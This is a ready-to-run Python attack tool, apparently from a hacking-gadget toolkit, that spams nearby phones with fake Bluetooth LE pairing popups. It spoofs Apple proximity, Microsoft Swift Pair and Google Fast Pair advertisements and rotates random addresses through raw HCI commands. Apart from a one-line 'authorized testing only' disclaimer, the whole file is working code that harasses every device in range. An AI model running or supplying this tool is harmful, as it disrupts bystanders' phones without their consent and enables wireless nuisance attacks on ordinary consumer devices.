#!/usr/bin/env python3
"""
Tunnel R.A.T. - Bluetooth spam  (CardputerZero)   "The Gnaw Crew"
Floods nearby phones with BLE pairing / proximity popups by rotating fake
advertisements (Apple proximity, Microsoft Swift Pair, Google Fast Pair) with a
fresh random address each burst.  Root; needs a Bluetooth adapter (hci0).
Authorized testing / awareness demos ONLY - it is a nuisance to everyone in range.

  tr-btspam.py apple | swift | fastpair | all   (default all)

Master Splinter: "A ninja must be able to see in the dark" - so we make the dark noisy.
"""
import os, sys, time, random, subprocess, select

HCI = os.environ.get("TR_HCI", "hci0")


def have(c):
    from shutil import which
    return which(c) is not None


def hci(*words):
    """send a raw HCI command via hcitool: ogf ocf b0 b1 ..."""
    subprocess.run(["hcitool", "-i", HCI, "cmd"] + list(words),
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def set_random_addr():
    a = [random.randint(0, 255) for _ in range(6)]
    a[5] |= 0xC0  # static random address top bits
    hci("0x08", "0x0005", *["%02X" % b for b in a])


def set_adv(data):
    data = data[:31]
    payload = [len(data)] + list(data) + [0] * (31 - len(data))
    hci("0x08", "0x0008", *["%02X" % b for b in payload])


def enable(on):
    hci("0x08", "0x000A", "01" if on else "00")


def set_params():
    # advertising interval ~ 20-30ms, ADV_IND, all channels
    hci("0x08", "0x0006", "20", "00", "30", "00", "03", "00", "00",
        "00", "00", "00", "00", "00", "00", "07", "00")


# ---- payload builders (manufacturer / service data blobs) -------------------
APPLE_MODELS = [0x0E20, 0x0A20, 0x0055, 0x0030, 0x0220, 0x0E30, 0x0320, 0x1320]  # AirPods/Max/Pencil...

def p_apple():
    m = random.choice(APPLE_MODELS)
    d = [0x1E, 0xFF, 0x4C, 0x00, 0x07, 0x19, 0x07, (m >> 8) & 0xFF, m & 0xFF,
         0x55, 0xAA, 0x30, 0x01, 0x00, 0x00, 0x45, 0x12, 0x12, 0x12]
    d += [random.randint(0, 255) for _ in range(31 - len(d))]
    return d[:31]


SWIFT_NAMES = [b"Rat Buds", b"Splinter", b"Cheese", b"Whisker", b"Mouse Trap"]

def p_swift():
    name = random.choice(SWIFT_NAMES)
    body = [0x06, 0x00, 0x03, 0x00, 0x80] + list(name)
    return [len(body) + 1, 0xFF] + body


FASTPAIR_IDS = [0xCD8256, 0x00000D, 0x0E20D1, 0x02AA91, 0xF52494]

def p_fastpair():
    mid = random.choice(FASTPAIR_IDS)
    return [0x03, 0x03, 0x2C, 0xFE,
            0x06, 0x16, 0x2C, 0xFE, (mid >> 16) & 0xFF, (mid >> 8) & 0xFF, mid & 0xFF]


BUILD = {"apple": p_apple, "swift": p_swift, "fastpair": p_fastpair}


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else "all"
    print("  == THE GNAW CREW - Bluetooth popup swarm ==")
    print("  adapter %s   (authorized testing only)" % HCI)
    if not have("hcitool"):
        print("\n  needs 'hcitool' (bluez).  install:  sudo apt install bluez")
        input("\n  press Enter "); return
    # bring the adapter up
    subprocess.run(["hciconfig", HCI, "up"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    if subprocess.run(["hciconfig", HCI], capture_output=True, text=True).returncode != 0:
        print("\n  no Bluetooth adapter at %s - plug a BT dongle in, or set TR_HCI." % HCI)
        input("\n  press Enter "); return
    builders = list(BUILD.values()) if mode == "all" else [BUILD.get(mode, p_apple)]
    names = ("Apple+Swift+FastPair" if mode == "all" else mode)
    print("  swarming: %s" % names)
    print("  'Death comes for us all... but ideas live forever.' - Splinter")
    print("  --- press Esc / q / Ctrl-C to call off the swarm ---\n")
    set_params()
    sent = 0
    try:
        while True:
            set_random_addr()
            set_adv(random.choice(builders)())
            enable(True)
            sent += 1
            if sent % 20 == 0:
                sys.stdout.write("\r  popups flung: %d   " % sent); sys.stdout.flush()
            time.sleep(0.18)
            enable(False)
            # stop on any keypress from the terminal
            r, _, _ = select.select([sys.stdin], [], [], 0)
            if r:
                c = sys.stdin.read(1)
                if c in ("q", "`", "\x1b", "\x03", "\n"):
                    break
    except KeyboardInterrupt:
        pass
    finally:
        enable(False)
    print("\n  swarm stood down after %d popups. The sewer is quiet again." % sent)
    time.sleep(0.6)


if __name__ == "__main__":
    try:
        main()
    except Exception as e:
        sys.stderr.write("btspam: %r\n" % e)
        sys.exit(1)
